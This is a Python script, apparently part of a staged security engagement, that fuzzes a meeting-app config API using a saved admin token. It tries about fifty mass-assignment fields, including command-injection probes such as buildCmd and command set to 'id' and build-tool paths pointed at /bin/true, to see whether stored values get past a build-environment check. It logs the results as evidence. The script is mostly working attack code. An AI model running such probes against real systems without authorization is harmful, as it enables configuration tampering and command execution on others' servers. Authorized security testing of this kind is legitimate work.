#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase20a: meeting-app config mass-assignment fuzz - can stored fields satisfy the '打包环境未就绪' gate?"""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
MID = "zzbuwi95jrvf"
FIELDS = [
    ("buildEnv", "/tmp"), ("env", "production"), ("envReady", True), ("envReady", "true"),
    ("buildReady", True), ("ready", True), ("force", True), ("forceBuild", True),
    ("skipEnvCheck", True), ("skipCheck", True), ("skipEnv", True), ("noCheck", True),
    ("gradle", "/bin/true"), ("gradleHome", "/tmp"), ("javaHome", "/tmp"), ("java_home", "/tmp"),
    ("sdkPath", "/tmp"), ("androidSdk", "/tmp"), ("androidHome", "/tmp"), ("ANDROID_HOME", "/tmp"),
    ("toolPath", "/bin/true"), ("buildTool", "/bin/true"), ("buildToolPath", "/bin/true"),
    ("templatePath", "/tmp"), ("workDir", "/tmp"), ("outputDir", "/tmp"), ("apkPath", "/tmp/q7k2.apk"),
    ("apkName", "q7k2.apk"), ("packageName", "com.q7k2.test"), ("applicationId", "com.q7k2.test"),
    ("buildCmd", "id"), ("buildCommand", "id"), ("cmd", "id"), ("command", "id"),
    ("script", "id"), ("scriptPath", "/tmp/q7k2.sh"), ("packager", "gradle"), ("dockerImage", "q7k2"),
    ("docker", True), ("nodePath", "/usr/bin/node"), ("pythonPath", "/usr/bin/python3"),
    ("mode", "build"), ("debug", True), ("localBuild", True), ("useLocal", True), ("engine", "local"),
    ("builder", "local"), ("buildServer", "http://127.0.0.1:3000"), ("builderUrl", "http://127.0.0.1:3000"),
    ("buildUrl", "http://127.0.0.1:3000"), ("platform", "android"), ("target", "android"),
    ("remote", False), ("apkUrl", "http://127.0.0.1/q7k2.apk"),
]
out = []
def call(tag, method, path, body=None, timeout=25):
    r = send(method, path, token=T, json_body=body, proxy=P, timeout=timeout)
    j = jbody(r, 600)
    return r, j
# baseline
_, j0 = call("baseline_gen", "POST", "/api/meeting-app/generate", {"meetingId": MID})
base_msg = (j0 or {}).get("msg")
print("BASELINE generate:", json.dumps(j0, ensure_ascii=False)[:300], flush=True)
out.append({"tag": "baseline_generate", "resp": j0})
for k, v in FIELDS:
    cfg = {"meetingId": MID, k: v}
    _, jc = call("cfg_" + k, "POST", "/api/meeting-app/config", cfg)
    _, jg = call("gen_" + k, "POST", "/api/meeting-app/generate", {"meetingId": MID}, timeout=30)
    msg = (jg or {}).get("msg")
    code = (jg or {}).get("code")
    stored = ((jc or {}).get("data") or {}).get("config") if isinstance((jc or {}).get("data"), dict) else None
    rec = {"field": k, "value": v, "cfg_code": (jc or {}).get("code"), "cfg_msg": (jc or {}).get("msg"),
           "gen_code": code, "gen_msg": msg, "gen_data": (jg or {}).get("data"),
           "stored_keys": sorted(list((stored or {}).keys()))[:6] if isinstance(stored, dict) else stored}
    out.append(rec)
    flag = "" if (msg == base_msg and code == 1) else "  <<< DIFF"
    print(k, "=", repr(v), "| cfg:", (jc or {}).get("code"), (jc or {}).get("msg"), "| gen:", code, msg, flag, flush=True)
    time.sleep(0.15)
# try to restore config to minimal
_, jr = call("restore_gen", "POST", "/api/meeting-app/generate", {"meetingId": MID})
print("after-restore generate msg:", (jr or {}).get("msg"), flush=True)
_, jcfg = call("final_cfg", "GET", "/api/meeting-app/config")
print("final config:", json.dumps(jcfg, ensure_ascii=False)[:800], flush=True)
out.append({"tag": "final_config", "resp": jcfg})
json.dump(out, open(os.path.join(HERE, "evidence", "p20a_envbypass_fuzz.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
